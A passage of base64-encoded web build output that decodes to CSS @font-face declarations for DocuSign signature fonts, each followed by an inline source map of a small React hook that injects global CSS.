ZIYkc5aVlXeERjM011YW5NaVhTd2libUZ0WlhNaU9sdGRMQ0p0WVhCd2FXNW5jeUk2SWtGQk1FSnpReUlzSW1acGJHVWlPaUl1TGk4dUxpOHVMaTh1TGk5emNtTXZhVzUwWlhKdVlXd3ZhRzl2YTNNdmRYTmxSMnh2WW1Gc1EzTnpMbXB6SWl3aWMyOTFjbU5sYzBOdmJuUmxiblFpT2xzaWFXMXdiM0owSUZKbFlXTjBMQ0I3SUhWelpVVm1abVZqZEN3Z2RYTmxVbVZtSUgwZ1puSnZiU0FuY21WaFkzUW5YRzVjYm1sdGNHOXlkQ0JTWldGamRFUlBUU0JtY205dElDZHlaV0ZqZEMxa2IyMG5YRzVwYlhCdmNuUWdleUJIYkc5aVlXd3NJR056Y3lCOUlHWnliMjBnSjBCbGJXOTBhVzl1TDJOdmNtVW5YRzVwYlhCdmNuUWdleUJrYjJOMWJXVnVkQ0I5SUdaeWIyMGdKeTR1THk0dUwzTjFjSEJ2Y25RdlYyVmlRVkJKSjF4dVhHNHZLaXBjYmlBcUlFRWdZM1Z6ZEc5dElGSmxZV04wSUdodmIyc2dkR2hoZENCcGJuTmxjblJ6SUVOVFV5QnBiblJ2SUhSb1pTQkVUMDBzSUhWelpXWjFiQ0JtYjNJZ1lXUmthVzVuWEc0Z0tpQkRVMU1nY21WelpYUnpJQzhnYm05eWJXRnNhWHBoZEdsdmJpQXZJR0poYzJVZ2MzUjViR1Z6TGx4dUlDcGNiaUFxSUZkb1pXNGdkR2hsSUdOdmJYQnZibVZ1ZENCMWMybHVaeUIwYUdseklHaHZiMnNnYVhNZ2RXNXRiM1Z1ZEdWa0xDQjBhR1VnUTFOVElIUm9ZWFFnZDJGeklHbHVjMlZ5ZEdWa1hHNGdLaUJwY3lCeVpXMXZkbVZrSUdGeklIQmhjblFnYjJZZ2FYUnpJR05zWldGdWRYQXVYRzRnS2x4dUlDb2dRSEJoY21GdElIdHpkSEpwYm1kOUlHZHNiMkpoYkVOemN5QXRJRUVnYzNSeWFXNW5JR052Ym5SaGFXNXBibWNnUTFOVElISjFiR1Z6SUhSdklHSmxJR2x1YzJWeWRHVmtJR2x1ZEc4Z2RHaGxJRVJQVFM1Y2JpQXFJRUJ3WVhKaGJTQjdZbTl2YkdWaGJuMGdXM1Z6WlZKMWJHVnpQWFJ5ZFdWZElDMGdRU0JpYjI5c1pXRnVJSE53WldOcFpubHBibWNnZDJobGRHaGxjaUJ2Y2lCdWIzUWdkR2hsSUhCeWIzWnBaR1ZrSUhOMGVXeGxjMXh1SUNvZ2MyaHZkV3hrSUdKbElHbHVjMlZ5ZEdWa0xpQk9UMVJGT2lCU1pXRmpkQ0JvYjI5cmN5QmpZVzV1YjNRZ1ltVWdZMjl1WkdsMGFXOXVZV3hzZVNCbGVHVmpkWFJsWkN3Z2MyOGdkR2hwY3lCaWIyOXNaV0Z1WEc0Z0tpQnBjeUJ3Y205MmFXUmxaQ0JoY3lCaElHMWxZVzV6SUc5bUlHUjVibUZ0YVdOaGJHeDVJSFZ3WkdGMGFXNW5JSGRvWlhSb1pYSWdiM0lnYm05MElIUm9aU0J3Y205MmFXUmxaQ0JEVTFNZ2NuVnNaWE5jYmlBcUlITm9iM1ZzWkNCaVpTQjFjMlZrTGx4dUlDb3ZYRzVqYjI1emRDQjFjMlZIYkc5aVlXeERjM01nUFNBb1oyeHZZbUZzUTNOekxDQjFjMlZTZFd4bGN5QTlJSFJ5ZFdVcElEMCtJSHRjYmlBZ1kyOXVjM1FnUjJ4dlltRnNRM056Uld4bGJXVnVkQ0E5SUhWelpWSmxaaWhrYjJOMWJXVnVkQzVqY21WaGRHVkZiR1Z0Wlc1MEtDZGthWFluS1NsY2JseHVJQ0IxYzJWRlptWmxZM1FvS0NrZ1BUNGdlMXh1SUNBZ0lHTnZibk4wSUhKbGJtUmxjbFJoY21kbGRDQTlJRWRzYjJKaGJFTnpjMFZzWlcxbGJuUXVZM1Z5Y21WdWRGeHVYRzRnSUNBZ2FXWWdLSFZ6WlZKMWJHVnpLU0I3WEc0Z0lDQWdJQ0JTWldGamRFUlBUUzV5Wlc1a1pYSW9QRWRzYjJKaGJDQnpkSGxzWlhNOWUyTnpjeWhuYkc5aVlXeERjM01wZlNBdlBpd2djbVZ1WkdWeVZHRnlaMlYwS1Z4dVhHNGdJQ0FnSUNCeVpYUjFjbTRnS0NrZ1BUNGdVbVZoWTNSRVQwMHVkVzV0YjNWdWRFTnZiWEJ2Ym1WdWRFRjBUbTlrWlNoeVpXNWtaWEpVWVhKblpYUXBYRzRnSUNBZ2ZWeHVYRzRnSUNBZ2NtVjBkWEp1SUNncElEMCtJSHQ5WEc0Z0lIMHNJRnRuYkc5aVlXeERjM01zSUhWelpWSjFiR1Z6WFNsY2JuMWNibHh1Wlhod2IzSjBJR1JsWm1GMWJIUWdkWE5sUjJ4dlltRnNRM056WEc0aVhYMD0gKi9cclxuXHJcblxyXG5AZm9udC1mYWNlIHtcclxuICAgIGZvbnQtZmFtaWx5OiBcIjZfRG9jdXNpZ25cIjtcclxuICAgIGZvbnQtc3R5bGU6IG5vcm1hbDtcclxuICAgIGZvbnQtd2VpZ2h0OiBub3JtYWw7XHJcbiAgICBzcmM6IHVybChcImh0dHBzOi8vZG9jdWNkbi1hLmFrYW1haWhkLm5ldC9vbGl2ZS9mb250cy8yLjguMC82X0RvY3VzaWduLmVvdD8jaWVmaXhcIilcclxuICAgICAgICAgICAgZm9ybWF0KFwiZW1iZWRkZWQtb3BlbnR5cGVcIiksXHJcbiAgICAgICAgdXJsKFwiaHR0cHM6Ly9kb2N1Y2RuLWEuYWthbWFpaGQubmV0L29saXZlL2ZvbnRzLzIuOC4wLzZfRG9jdXNpZ24ud29mZlwiKVxyXG4gICAgICAgICAgICBmb3JtYXQoXCJ3b2ZmXCIpLFxyXG4gICAgICAgIHVybChcImh0dHBzOi8vZG9jdWNkbi1hLmFrYW1haWhkLm5ldC9vbGl2ZS9mb250cy8yLjguMC82X0RvY3VzaWduLnR0ZlwiKVxyXG4gICAgICAgICAgICBmb3JtYXQoXCJ0cnVldHlwZVwiKSxcclxuICAgICAgICB1cmwoXCJodHRwczovL2RvY3VjZG4tYS5ha2FtYWloZC5uZXQvb2xpdmUvZm9udHMvMi44LjAvNl9Eb2N1c2lnbi5zdmcjNl9Eb2N1c2lnblwiKVxyXG4gICAgICAgICAgICBmb3JtYXQoXCJzdmdcIik7XHJcbn0gLyojIHNvdXJjZU1hcHBpbmdVUkw9ZGF0YTphcHBsaWNhdGlvbi9qc29uO2NoYXJzZXQ9dXRmLTg7YmFzZTY0LGV5SjJaWEp6YVc5dUlqb3pMQ0p6YjNWeVkyVnpJanBiSWk0dUx5NHVMeTR1THk0dUwzTnlZeTlwYm5SbGNtNWhiQzlvYjI5cmN5OTFjMlZIYkc5aVlXeERjM011YW5NaVhTd2libUZ0WlhNaU9sdGRMQ0p0WVhCd2FXNW5jeUk2SWtGQk1FSnpReUlzSW1acGJHVWlPaUl1TGk4dUxpOHVMaTh1TGk5emNtTXZhVzUwWlhKdVlXd3ZhRzl2YTNNdmRYTmxSMnh2WW1Gc1EzTnpMbXB6SWl3aWMyOTFjbU5sYzBOdmJuUmxiblFpT2xzaWFXMXdiM0owSUZKbFlXTjBMQ0I3SUhWelpVVm1abVZqZEN3Z2RYTmxVbVZtSUgwZ1puSnZiU0FuY21WaFkzUW5YRzVjYm1sdGNHOXlkQ0JTWldGamRFUlBUU0JtY205dElDZHlaV0ZqZEMxa2IyMG5YRzVwYlhCdmNuUWdleUJIYkc5aVlXd3NJR056Y3lCOUlHWnliMjBnSjBCbGJXOTBhVzl1TDJOdmNtVW5YRzVwYlhCdmNuUWdleUJrYjJOMWJXVnVkQ0I5SUdaeWIyMGdKeTR1THk0dUwzTjFjSEJ2Y25RdlYyVmlRVkJKSjF4dVhHNHZLaXBjYmlBcUlFRWdZM1Z6ZEc5dElGSmxZV04wSUdodmIyc2dkR2hoZENCcGJuTmxjblJ6SUVOVFV5QnBiblJ2SUhSb1pTQkVUMDBzSUhWelpXWjFiQ0JtYjNJZ1lXUmthVzVuWEc0Z0tpQkRVMU1nY21WelpYUnpJQzhnYm05eWJXRnNhWHBoZEdsdmJpQXZJR0poYzJVZ2MzUjViR1Z6TGx4dUlDcGNiaUFxSUZkb1pXNGdkR2hsSUdOdmJYQnZibVZ1ZENCMWMybHVaeUIwYUdseklHaHZiMnNnYVhNZ2RXNXRiM1Z1ZEdWa0xDQjBhR1VnUTFOVElIUm9ZWFFnZDJGeklHbHVjMlZ5ZEdWa1hHNGdLaUJwY3lCeVpXMXZkbVZrSUdGeklIQmhjblFnYjJZZ2FYUnpJR05zWldGdWRYQXVYRzRnS2x4dUlDb2dRSEJoY21GdElIdHpkSEpwYm1kOUlHZHNiMkpoYkVOemN5QXRJRUVnYzNSeWFXNW5JR052Ym5SaGFXNXBibWNnUTFOVElISjFiR1Z6SUhSdklHSmxJR2x1YzJWeWRHVmtJR2x1ZEc4Z2RHaGxJRVJQVFM1Y2JpQXFJRUJ3WVhKaGJTQjdZbTl2YkdWaGJuMGdXM1Z6WlZKMWJHVnpQWFJ5ZFdWZElDMGdRU0JpYjI5c1pXRnVJSE53WldOcFpubHBibWNnZDJobGRHaGxjaUJ2Y2lCdWIzUWdkR2hsSUhCeWIzWnBaR1ZrSUhOMGVXeGxjMXh1SUNvZ2MyaHZkV3hrSUdKbElHbHVjMlZ5ZEdWa0xpQk9UMVJGT2lCU1pXRmpkQ0JvYjI5cmN5QmpZVzV1YjNRZ1ltVWdZMjl1WkdsMGFXOXVZV3hzZVNCbGVHVmpkWFJsWkN3Z2MyOGdkR2hwY3lCaWIyOXNaV0Z1WEc0Z0tpQnBjeUJ3Y205MmFXUmxaQ0JoY3lCaElHMWxZVzV6SUc5bUlHUjVibUZ0YVdOaGJHeDVJSFZ3WkdGMGFXNW5JSGRvWlhSb1pYSWdiM0lnYm05MElIUm9aU0J3Y205MmFXUmxaQ0JEVTFNZ2NuVnNaWE5jYmlBcUlITm9iM1ZzWkNCaVpTQjFjMlZrTGx4dUlDb3ZYRzVqYjI1emRDQjFjMlZIYkc5aVlXeERjM01nUFNBb1oyeHZZbUZzUTNOekxDQjFjMlZTZFd4bGN5QTlJSFJ5ZFdVcElEMCtJSHRjYmlBZ1kyOXVjM1FnUjJ4dlltRnNRM056Uld4bGJXVnVkQ0E5SUhWelpWSmxaaWhrYjJOMWJXVnVkQzVqY21WaGRHVkZiR1Z0Wlc1MEtDZGthWFluS1NsY2JseHVJQ0IxYzJWRlptWmxZM1FvS0NrZ1BUNGdlMXh1SUNBZ0lHTnZibk4wSUhKbGJtUmxjbFJoY21kbGRDQTlJRWRzYjJKaGJFTnpjMFZzWlcxbGJuUXVZM1Z5Y21WdWRGeHVYRzRnSUNBZ2FXWWdLSFZ6WlZKMWJHVnpLU0I3WEc0Z0lDQWdJQ0JTWldGamRFUlBUUzV5Wlc1a1pYSW9QRWRzYjJKaGJDQnpkSGxzWlhNOWUyTnpjeWhuYkc5aVlXeERjM01wZlNBdlBpd2djbVZ1WkdWeVZHRnlaMlYwS1Z4dVhHNGdJQ0FnSUNCeVpYUjFjbTRnS0NrZ1BUNGdVbVZoWTNSRVQwMHVkVzV0YjNWdWRFTnZiWEJ2Ym1WdWRFRjBUbTlrWlNoeVpXNWtaWEpVWVhKblpYUXBYRzRnSUNBZ2ZWeHVYRzRnSUNBZ2NtVjBkWEp1SUNncElEMCtJSHQ5WEc0Z0lIMHNJRnRuYkc5aVlXeERjM01zSUhWelpWSjFiR1Z6WFNsY2JuMWNibHh1Wlhod2IzSjBJR1JsWm1GMWJIUWdkWE5sUjJ4dlltRnNRM056WEc0aVhYMD0gKi9cclxuXHJcblxyXG5AZm9udC1mYWNlIHtcclxuICAgIGZvbnQtZmFtaWx5OiBcIjdfRG9jdXNpZ25cIjtcclxuICAgIGZvbnQtc3R5bGU6IG5vcm1hbDtcclxuICAgIGZvbnQtd2VpZ2h0OiBub3JtYWw7XHJcbiAgICBzcmM6IHVybChcImh0dHBzOi8vZG9jdWNkbi1hLmFrYW1haWhkLm5ldC9vbGl2ZS9mb250cy8yLjguMC83X0RvY3VzaWduLmVvdD8jaWVmaXhcIilcclxuICAgICAgICAgICAgZm9ybWF0KFwiZW1iZWRkZWQtb3BlbnR5cGVcIiksXHJcbiAgICAgICAgdXJsKFwiaHR0cHM6Ly9kb2N1Y2RuLWEuYWthbWFpaGQubmV0L29saXZlL2ZvbnRzLzIuOC4wLzdfRG9jdXNpZ24ud29mZlwiKVxyXG4gICAgICAgICAgICBmb3JtYXQoXCJ3b2ZmXCIpLFxyXG4gICAgICAgIHVybChcImh0dHBzOi8vZG9jdWNkbi1hLmFrYW1haWhkLm5ldC9vbGl2ZS9mb250cy8yLjguMC83X0RvY3VzaWduLnR0ZlwiKVxyXG4gICAgICAgICAgICBmb3JtYXQoXCJ0cnVldHlwZVwiKSxcclxuICAgICAgICB1cmwoXCJodHRwczovL2RvY3VjZG4tYS5ha2FtYWloZC5uZXQvb2xpdmUvZm9udHMvMi44LjAvN19Eb2N1c2lnbi5zdmcjN19Eb2N1c2lnblwiKVxyXG4gICAgICAgICAgICBmb3JtYXQoXCJzdmdcIik7XHJcbn0gLyojIHNvdXJjZU1hcHBpbmdVUkw9ZGF0YTphcHBsaWNhdGlvbi9qc29uO2NoYXJzZXQ9dXRmLTg7YmFzZTY0LGV5SjJaWEp6YVc5dUlqb3pMQ0p6YjNWeVkyVnpJanBiSWk0dUx5NHVMeTR1THk0dUwzTnlZeTlwYm5SbGNtNWhiQzlvYjI5cmN5OTFjMlZIYkc5aVlXeERjM011YW5NaVhTd2libUZ0WlhNaU9sdGRMQ0p0WVhCd2FXNW5jeUk2SWtGQk1FSnpReUlzSW1acGJHVWlPaUl1TGk4dUxpOHVMaTh1TGk5emNtTXZhVzUwWlhKdVlXd3ZhRzl2YTNNdmRYTmxSMnh2WW1Gc1EzTnpMbXB6SWl3aWMyOTFjbU5sYzBOdmJuUmxiblFpT2xzaWFXMXdiM0owSUZKbFlXTjBMQ0I3SUhWelpVVm1abVZqZEN3Z2RYTmxVbVZtSUgwZ1puSnZiU0FuY21WaFkzUW5YRzVjYm1sdGNHOXlkQ0JTWldGamRFUlBUU0JtY205dElDZHlaV0ZqZEMxa2IyMG5YRzVwYlhCdmNuUWdleUJIYkc5aVlXd3NJR056Y3lCOUlHWnliMjBnSjBCbGJXOTBhVzl1TDJOdmNtVW5YRzVwYlhCdmNuUWdleUJrYjJOMWJXVnVkQ0I5SUdaeWIyMGdKeTR1THk0dUwzTjFjSEJ2Y25RdlYyVmlRVkJKSjF4dVhHNHZLaXBjYmlBcUlFRWdZM1Z6ZEc5dElGSmxZV04wSUdodmIyc2dkR2hoZENCcGJuTmxjblJ6SUVOVFV5QnBiblJ2SUhSb1pTQkVUMDBzSUhWelpXWjFiQ0JtYjNJZ1lXUmthVzVuWEc0Z0tpQkRVMU1nY21WelpYUnpJQzhnYm05eWJXRnNhWHBoZEdsdmJpQXZJR0poYzJVZ2MzUjViR1Z6TGx4dUlDcGNiaUFxSUZkb1pXNGdkR2hsSUdOdmJYQnZibVZ1ZENCMWMybHVaeUIwYUdseklHaHZiMnNnYVhNZ2RXNXRiM1Z1ZEdWa0xDQjBhR1VnUTFOVElIUm9ZWFFnZDJGeklHbHVjMlZ5ZEdWa1hHNGdLaUJwY3lCeVpXMXZkbVZrSUdGeklIQmhjblFnYjJZZ2FYUnpJR05zWldGdWRYQXVYRzRnS2x4dUlDb2dRSEJoY21GdElIdHpkSEpwYm1kOUlHZHNiMkpoYkVOemN5QXRJRUVnYzNSeWFXNW5JR052Ym5SaGFXNXBibWNnUTFOVElISjFiR1Z6SUhSdklHSmxJR2x1YzJWeWRHVmtJR2x1ZEc4Z2RHaGxJRVJQVFM1Y2JpQXFJRUJ3WVhKaGJTQjdZbTl2YkdWaGJuMGdXM1Z6WlZKMWJHVnpQWFJ5ZFdWZElDMGdRU0JpYjI5c1pXRnVJSE53WldOcFpubHBibWNnZDJobGRHaGxjaUJ2Y2lCdWIzUWdkR2hsSUhCeWIzWnBaR1ZrSUhOMGVXeGxjMXh1SUNvZ2MyaHZkV3hrSUdKbElHbHVjMlZ5ZEdWa0xpQk9UMVJGT2lCU1pXRmpkQ0JvYjI5cmN5QmpZVzV1YjNRZ1ltVWdZMjl1WkdsMGFXOXVZV3hzZVNCbGVHVmpkWFJsWkN3Z2MyOGdkR2hwY3lCaWIyOXNaV0Z1WEc0Z0tpQnBjeUJ3Y205MmFXUmxaQ0JoY3lCaElHMWxZVzV6SUc5bUlHUjVibUZ0YVdOaGJHeDVJSFZ3WkdGMGFXNW5JSGRvWlhSb1pYSWdiM0lnYm05MElIUm9aU0J3Y205MmFXUmxaQ0JEVTFNZ2NuVnNaWE5jYmlBcUlITm9iM1ZzWkNCaVpTQjFjMlZrTGx4dUlDb3ZYRzVqYjI1emRDQjFjMlZIYkc5aVlXeERjM01nUFNBb1oyeHZZbUZzUTNOekxDQjFjMlZTZFd4bGN5QTlJSFJ5ZFdVcElEMCtJSHRjYmlBZ1kyOXVjM1FnUjJ4dlltRnNRM056Uld4bGJXVnVkQ0E5SUhWelpWSmxaaWhrYjJOMWJXVnVkQzVqY21WaGRHVkZiR1Z0Wlc1MEtDZGthWFluS1NsY2JseHVJQ0IxYzJWRlptWmxZM1FvS0NrZ1BUNGdlMXh1SUNBZ0lHTnZibk4wSUhKbGJtUmxjbFJoY21kbGRDQTlJRWRzYjJKaGJFTnpjMFZzWlcxbGJuUXVZM1Z5Y21WdWRGeHVYRzRnSUNBZ2FXWWdLSFZ6WlZKMWJHVnpLU0I3WEc0Z0lDQWdJQ0JTWldGamRFUlBUUzV5Wlc1a1pYSW9QRWRzYjJKaGJDQnpkSGxzWlhNOWUyTnpjeWhuYkc5aVlXeERjM01wZlNBdlBpd2djbVZ1WkdWeVZHRnlaMlYwS1Z4dVhHNGdJQ0FnSUNCeVpYUjFjbTRnS0NrZ1BUNGdVbVZoWTNSRVQwMHVkVzV0YjNWdWRFTnZiWEJ2Ym1WdWRFRjBUbTlrWlNoeVpXNWtaWEpVWVhKblpYUXBYRzRnSUNBZ2ZWeHVYRzRnSUNBZ2NtVjBkWEp1SUNncElEMCtJSHQ5WEc0Z0lIMHNJRnRuYkc5aVlXeERjM01zSUhWelpWSjFiR1Z6WFNsY2JuMWNibHh1Wlhod2IzSjBJR1JsWm1GMWJIUWdkWE5sUjJ4dlltRnNRM056WEc0aVhYMD0gKi9cclxuXHJcblxyXG5AZm9udC1mYWNlIHtcclxuICAgIGZvbnQtZmFtaWx5OiBcIjhfRG9jdXNpZ25cIjtcclxuICAgIGZvbnQtc3R5bGU6IG5vcm1hbDtcclxuICAgIGZvbnQtd2VpZ2h0OiBub3JtYWw7XHJcbiAgICBzcmM6IHVybChcImh0dHBzOi8vZG9jdWNkbi1hLmFrYW1haWhkLm5ldC9vbGl2ZS9mb250cy8yLjguMC84X0RvY3VzaWduLmVvdD8jaWVmaXhcIilcclxuICAgICAgICAgICAgZm9ybWF0KFwiZW1iZWRkZWQtb3BlbnR5cGVcIiksXHJcbiAgICAgICAgdXJsKFwiaHR0cHM6Ly9kb2N1Y2RuLWEuYWthbWFpaGQubmV0L29saXZlL2ZvbnRzLzIuOC4wLzhfRG9jdXNpZ24ud29mZlwiKVxyXG4gICAgICAgICAgICBmb3JtYXQoXCJ3b2ZmXCIpLFxyXG4gICAgICAgIHVybChcImh0dHBzOi8vZG9jdWNkbi1hLmFrYW1haWhkLm5ldC9vbGl2ZS9mb250cy8yLjguMC84X0RvY3VzaWduLnR0ZlwiKVxyXG4gICAgICAgICAgICBmb3JtYXQoXCJ0cnVldHlwZVwiKSxcclxuICAgICAgICB1cmwoXCJodHRwczovL2RvY3VjZG4tYS5ha2FtYWloZC5uZXQvb2xpdmUvZm9udHMvMi44LjAvOF9Eb2N1c2lnbi5zdmcjOF9Eb2N1c2lnblwiKVxyXG4gICAgICAgICAgICBmb3JtYXQoXCJzdmdcIik7XHJcbn0gLyojIHNvdXJjZU1hcHBpbmdVUkw9ZGF0YTphcHBsaWNhdGlvbi9qc29uO2NoYXJzZXQ9dXRmLTg7YmFzZTY0LGV5SjJaWEp6YVc5dUlqb3pMQ0p6YjNWeVkyVnpJanBiSWk0dUx5NHVMeTR1THk0dUwzTnlZeTlwYm5SbGNtNWhiQzlvYjI5cmN5OTFjMlZIYkc5aVlXeERjM011YW5NaVhTd2libUZ0WlhNaU9sdGRMQ0p0WVhCd2FXNW5jeUk2SWtGQk1FSnpReUlzSW1acGJHVWlPaUl1TGk4dUxpOHVMaTh1TGk5emNtTXZhVzUwWlhKdVlXd3ZhRzl2YTNNdmRYTmxSMnh2WW1Gc1EzTnpMbXB6SWl3aWMyOTFjbU5sYzBOdmJuUmxiblFpT2xzaWFXMXdiM0owSUZKbFlXTjBMQ0I3SUhWelpVVm1abVZqZEN3Z2RYTmxVbVZtSUgwZ1puSnZiU0FuY21WaFkzUW5YRzVjYm1sdGNHOXlkQ0JTWldGamRFUlBUU0JtY205dElDZHlaV0ZqZEMxa2IyMG5YRzVwYlhCdmNuUWdleUJIYkc5aVlXd3NJR056Y3lCOUlHWnliMjBnSjBCbGJXOTBhVzl1TDJOdmNtVW5YRzVwYlhCdmNuUWdleUJrYjJOMWJXVnVkQ0I5SUdaeWIyMGdKeTR1THk0dUwzTjFjSEJ2Y25RdlYyVmlRVkJKSjF4dVhHNHZLaXBjYmlBcUlFRWdZM1Z6ZEc5dElGSmxZV04wSUdodmIyc2dkR2hoZENCcGJuTmxjblJ6SUVOVFV5QnBiblJ2SUhSb1pTQkVUMDBzSUhWelpXWjFiQ0JtYjNJZ1lXUmthVzVuWEc0Z0tpQkRVMU1nY21WelpYUnpJQzhnYm05eWJXRnNhWHBoZEdsdmJpQXZJR0poYzJVZ2MzUjViR1Z6TGx4dUlDcGNiaUFxSUZkb1pXNGdkR2hsSUdOdmJYQnZibVZ1ZENCMWMybHVaeUIwYUdseklHaHZiMnNnYVhNZ2RXNXRiM1Z1ZEdWa0xDQjBhR1VnUTFOVElIUm9ZWFFnZDJGeklHbHVjMlZ5ZEdWa1hHNGdLaUJwY3lCeVpXMXZkbVZrSUdGeklIQmhjblFnYjJZZ2FYUnpJR05zWldGdWRYQXVYRzRnS2x4dUlDb2dRSEJoY21GdElIdHpkSEpwYm1kOUlHZHNiMkpoYkVOemN5QXRJRUVnYzNSeWFXNW5JR052Ym5SaGFXNXBibWNnUTFOVElISjFiR1Z6SUhSdklHSmxJR2x1YzJWeWRHVmtJR2x1ZEc4Z2RHaGxJRVJQVFM1Y2JpQXFJRUJ3WVhKaGJTQjdZbTl2YkdWaGJuMGdXM1Z6WlZKMWJHVnpQWFJ5ZFdWZElDMGdRU0JpYjI5c1pXRnVJSE53WldOcFpubHBibWNnZDJobGRHaGxjaUJ2Y2lCdWIzUWdkR2hsSUhCeWIzWnBaR1ZrSUhOMGVXeGxjMXh1SUNvZ2MyaHZkV3hrSUdKbElHbHVjMlZ5ZEdWa0xpQk9UMVJGT2lCU1pXRmpkQ0JvYjI5cmN5QmpZVzV1YjNRZ1ltVWdZMjl1WkdsMGFXOXVZV3hzZVNCbGVHVmpkWFJsWkN3Z2MyOGdkR2hwY3lCaWIyOXNaV0Z1WEc0Z0tpQnBjeUJ3Y205MmFXUmxaQ0JoY3lCaElHMWxZVzV6SUc5bUlHUjVibUZ0YVdOaGJHeDVJSFZ3WkdGMGFXNW5JSGRvWlhSb1pYSWdiM0lnYm05MElIUm9aU0J3Y205MmFXUmxaQ0JEVTFNZ2NuVnNaWE5jYmlBcUlITm9iM1ZzWkNCaVpTQjFjMlZrTGx4dUlDb3ZYRzVqYjI1emRDQjFjMlZIYkc5aVlXeERjM01nUFNBb1oyeHZZbUZzUTNOekxDQjFjMlZTZFd4bGN5QTlJSFJ5ZFdVcElEMCtJSHRjYmlBZ1kyOXVjM1FnUjJ4dlltRnNRM056Uld4bGJXVnVkQ0E5SUhWelpWSmxaaWhrYjJOMWJXVnVkQzVqY21WaGRHVkZiR1Z0Wlc1MEtDZGthWFluS1NsY2JseHVJQ0IxYzJWRlptWmxZM1FvS0NrZ1BUNGdlMXh1SUNBZ0lHTnZibk4wSUhKbGJtUmxjbFJoY21kbGRDQTlJRWRzYjJKaGJFTnpjMFZzWlcxbGJuUXVZM1Z5Y21WdWRGeHVYRzRnSUNBZ2FXWWdLSFZ6WlZKMWJHVnpLU0I3WEc0Z0lDQWdJQ0JTWldGamRFUlBUUzV5Wlc1a1pYSW9QRWRzYjJKaGJDQnpkSGxzWlhNOWUyTnpjeWhuYkc5aVlXeERjM01wZlNBdlBpd2djbVZ1WkdWeVZHRnlaMlYwS1Z4dVhHNGdJQ0FnSUNCeVpYUjFjbTRnS0NrZ1BUNGdVbVZoWTNSRVQwMHVkVzV0YjNWdWRFTnZiWEJ2Ym1WdWRFRjBUbTlrWlNoeVpXNWtaWEpVWVhKblpYUXBYRzRnSUNBZ2ZWeHVYRzRnSUNBZ2NtVjBkWEp1SUNncElEMCtJSHQ5WEc0Z0lIMHNJRnRuYkc5aVlXeERjM01zSUhWelpWSjFiR1Z6WFNsY2JuMWNibHh1Wlhod2IzSjBJR1JsWm1GMWJIUWdkWE5sUjJ4dlltRnNRM056WEc0aVhYMD0gKi9cclxuXHJcblxyXG5AZm9udC1mYWNlIHtcclxuICAgIGZvbnQtZmFtaWx5OiBcIk1pc3RyYWxcIjtcclxuICAgIGZvbnQtc3R5bGU6IG5vcm1hbDtcclxuICAgIGZvbnQtd2VpZ2h0OiBub3JtYWw7XHJcbiAgICBzcmM6IHVybChcImh0dHBzOi8vZG9jdWNkbi1hLmFrYW1haWhkLm5ldC9vbGl2ZS9mb250cy8yLjguMC9NaXN0cmFsLmVvdD8jaWVmaXhcIilcclxuICAgICAgICAgICAgZm9ybWF0KFwiZW1iZWRkZWQtb3BlbnR5cGVcIiksXHJcbiAgICAgICAgdXJsKFwiaHR0cHM6Ly9kb2N1Y2RuLWEuYWthbWFpaGQubmV0L29saXZlL2ZvbnRzLzIuOC4wL01pc3RyYWwud29mZlwiKVxyXG4gICAgICAgICAgICBmb3JtYXQoXCJ3b2ZmXCIpLFxyXG4gICAgICAgIHVybChcImh0dHBzOi8vZG9jdWNkbi1hLmFrYW1haWhkLm5ldC9vbGl2ZS9mb250cy8yLjguMC9NaXN0cmFsLnR0ZlwiKVxyXG4gICAgICAgICAgICBmb3JtYXQoXCJ0cnVldHlwZVwiKSxcclxuICAgICAgICB1cmwoXCJodHRwczovL2RvY3VjZG4tYS5ha2FtYWloZC5uZXQvb2xpdmUvZm9udHMvMi44LjAvTWlzdHJhbC5zdmcjTWlzdHJhbFwiKVxyXG4gICAgICAgICAgICBmb3JtYXQoXCJzdmdcIik7XHJcbn0gLyojIHNvdXJjZU1hcHBpbmdVUkw9ZGF0YTphcHBsaWNhdGlvbi9qc29uO2NoYXJzZXQ9dXRmLTg7YmFzZTY0LGV5SjJaWEp6YVc5dUlqb3pMQ0p6YjNWeVkyVnpJanBiSWk0dUx5NHVMeTR1THk0dUwzTnlZeTlwYm5SbGNtNWhiQzlvYjI5cmN5OTFjMlZIYkc5aVlXeERjM011YW5NaVhTd2libUZ0WlhNaU9sdGRMQ0p0WVhCd2FXNW5jeUk2SWtGQk1FSnpReUlzSW1acGJHVWlPaUl1TGk4dUxpOHVMaTh1TGk5emNtTXZhVzUwWlhKdVlXd3ZhRzl2YTNNdmRYTmxSMnh2WW1Gc1EzTnpMbXB6SWl3aWMyOTFjbU5sYzBOdmJuUmxiblFpT2xzaWFXMXdiM0owSUZKbFlXTjBMQ0I3SUhWelpVVm1abVZqZEN3Z2RYTmxVbVZtSUgwZ1puSnZiU0FuY21WaFkzUW5YRzVjYm1sdGNHOXlkQ0JTWldGamRFUlBUU0JtY205dElDZHlaV0ZqZEMxa2IyMG5YRzVwYlhCdmNuUWdleUJIYkc5aVlXd3NJR056Y3lCOUlHWnliMjBnSjBCbGJXOTBhVzl1TDJOdmNtVW5YRzVwYlhCdmNuUWdleUJrYjJOMWJXVnVkQ0I5SUdaeWIyMGdKeTR1THk0dUwzTjFjSEJ2Y25RdlYyVmlRVkJKSjF4dVhHNHZLaXBjYmlBcUlFRWdZM1Z6ZEc5dElGSmxZV04wSUdodmIyc2dkR2hoZENCcGJuTmxjblJ6SUVOVFV5QnBiblJ2SUhSb1pTQkVUMDBzSUhWelpXWjFiQ0JtYjNJZ1lXUmthVzVuWEc0Z0tpQkRVMU1nY21WelpYUnpJQzhnYm05eWJXRnNhWHBoZEdsdmJpQXZJR0poYzJVZ2MzUjViR1Z6TGx4dUlDcGNiaUFxSUZkb1pXNGdkR2hsSUdOdmJYQnZibVZ1ZENCMWMybHVaeUIwYUdseklHaHZiMnNnYVhNZ2RXNXRiM1Z1ZEdWa0xDQjBhR1VnUTFOVElIUm9ZWFFnZDJGeklHbHVjMlZ5ZEdWa1hHNGdLaUJwY3lCeVpXMXZkbVZrSUdGeklIQmhjblFnYjJZZ2FYUnpJR05zWldGdWRYQXVYRzRnS2x4dUlDb2dRSEJoY21GdElIdHpkSEpwYm1kOUlHZHNiMkpoYkVOemN5QXRJRUVnYzNSeWFXNW5JR052Ym5SaGFXNXBibWNnUTFOVElISjFiR1Z6SUhSdklHSmxJR2x1YzJWeWRHVmtJR2x1ZEc4Z2RHaGxJRVJQVFM1Y2JpQXFJRUJ3WVhKaGJTQjdZbTl2YkdWaGJuMGdXM1Z6WlZKMWJHVnpQWFJ5ZFdWZElDMGdRU0JpYjI5c1pXRnVJSE53WldOcFpubHBibWNnZDJobGRHaGxjaUJ2Y2lCd